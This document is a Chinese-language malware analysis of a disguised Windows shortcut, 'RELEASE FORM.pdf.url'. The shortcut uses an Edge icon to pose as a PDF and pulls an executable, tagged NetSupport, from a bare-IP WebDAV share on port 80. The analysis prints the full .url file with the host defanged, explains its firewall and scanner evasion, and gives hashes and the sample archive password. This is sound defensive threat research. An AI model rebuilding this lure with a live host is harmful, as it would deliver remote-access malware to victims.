# [sample] WinURL_NetSupport_2026Jun_ReleaseFormEdgeIconWebDAV_f141db13（2026-06-30 `RELEASE FORM.pdf.url`：Edge 图标伪装与裸 IP `@80` WebDAV 共享投递实样）

* **攻击类型**：其他用户行为诱骗 · 快捷方式图标伪装与裸 IP WebDAV 远程载荷投递
* **活跃时间与地区**：2026-06-30 首次捕获（MalwareBazaar 入库） · 面向 Windows 桌面终端；原档案未披露具体受害地区、感染规模与涉案金额
* **涉事软件与样本**：
  * **诱饵文件名与载体**：`RELEASE FORM.pdf.url`（MalwareBazaar 元数据记录交付名；Windows `InternetShortcut` 纯文本，体积 `229` 字节）
  * **图标伪装配置**：`IconFile=C:\Program Files (x86)\Microsoft\Edge\Application\msedge[.]exe`、`IconIndex=11`
  * **远程投递共享（已去活）**：`file://\\85[.]11[.]161[.]22@80\share\Rate_RATE_AGR_Jun29[.]exe`（MalwareBazaar 标注家族 `NetSupport-WebDAV`；远端 `.exe` 载荷未包含于当前单包归档内）
  * **SHA-256**：`f141db13721b9f0248e4eb482bd0462995c920595ed9e87e704f841543f63621`（加密归档 SHA-256：`78e10617962070b3a28fc401340a17a32d8d2882f49083aee90c74a196420058`，体积 `471` 字节）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/NetSupport-WebDAV_f141db13721b_f141db13721b9f0248e4eb482bd0462995c920595ed9e87e704f841543f63621.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/NetSupport-WebDAV_f141db13721b9f02.url`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：法务签署文档外观伪装与零载荷快捷方式投递

* **行为序列与强迫交互**：
  1. 攻击者以“签署/豁免表”主题命名投递 229 字节 `.url` 文件（元数据记录交付名为 `RELEASE FORM.pdf.url`），利用 Windows 资源管理器默认隐藏快捷方式扩展名的机制呈现 `.pdf` 假象。
  2. 文件内部显式指定 `msedge[.]exe` 的第 11 号图标索引，在系统默认使用 Edge 关联文档的环境中制造与常规 PDF 高度一致的视觉外观。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（本地 `.url` 实体仅包含快捷方式配置字段，无界面提示语或密码框控件）。

#### 阶段 2：用户双击触发裸 IP `@80` WebDAV UNC 挂载

* **行为序列与强迫交互**：
  1. 受害者双击伪装快捷方式后，Windows 解析 `URL=file://\\85[.]11[.]161[.]22@80\share\Rate_RATE_AGR_Jun29[.]exe`，经 WebClient 服务通过 HTTP 80 端口连接远端裸 IP WebDAV 共享目录。
  2. `@80` 端口语法避免依赖易受企业防火墙限制的 445/SMB 端口，且本地快捷方式本身不携带二进制载荷，降低静态内容查杀命中率。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：拉取远端可执行体与静态边界

* **行为序列与强迫交互**：
  1. 共享挂载成功后，系统从远端 `share` 目录拉取可执行程序 `Rate_RATE_AGR_Jun29[.]exe` 启动执行；历史情报标签将其归类为 `NetSupport` 远控投递链。
  2. 静态边界：本地归档仅保存该 229 字节 `.url` 文本，不包含远端 `.exe` 本体字节，因此其具体远控组件版本与后续交互行为无法仅凭本地样本字节直接验证。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **InternetShortcut 非常规 CLSID 与 `@80` UNC 结构（已去活）**：
  * 全文为 229 字节明文文本，头部使用非常规属性头 `{001261A0-0000-0000-A000-000000001213}` 与 `Prop3=19,2`（与同期 `4679ac1b` 样本模板结构一致），结合 `msedge[.]exe` 图标索引与裸 IP `@80` 共享语法构成远程投递链：
```ini
[{001261A0-0000-0000-A000-000000001213}]
Prop3=19,2
[InternetShortcut]
IconIndex=11
IconFile=C:\Program Files (x86)\Microsoft\Edge\Application\msedge[.]exe
IDList=
URL=file://\\85[.]11[.]161[.]22@80\share\Rate_RATE_AGR_Jun29[.]exe
HotKey=0
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇基于原档案记录与本地落盘实样静态核验整理）
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/f141db13721b9f0248e4eb482bd0462995c920595ed9e87e704f841543f63621/](https://bazaar.abuse.ch/sample/f141db13721b9f0248e4eb482bd0462995c920595ed9e87e704f841543f63621/)
  * **完整 SHA-256**：`f141db13721b9f0248e4eb482bd0462995c920595ed9e87e704f841543f63621`（加密归档 SHA-256：`78e10617962070b3a28fc401340a17a32d8d2882f49083aee90c74a196420058`）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/NetSupport-WebDAV_f141db13721b_f141db13721b9f0248e4eb482bd0462995c920595ed9e87e704f841543f63621.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/NetSupport-WebDAV_f141db13721b9f02.url`
  * **关联本地历史归档路径**：`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\f141db13721b9f02\f141db13721b9f0248e4eb482bd0462995c920595ed9e87e704f841543f63621.url`；`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\f141db13721b9f0248e4eb482bd0462995c920595ed9e87e704f841543f63621.zip`（归档密码 `infected`）
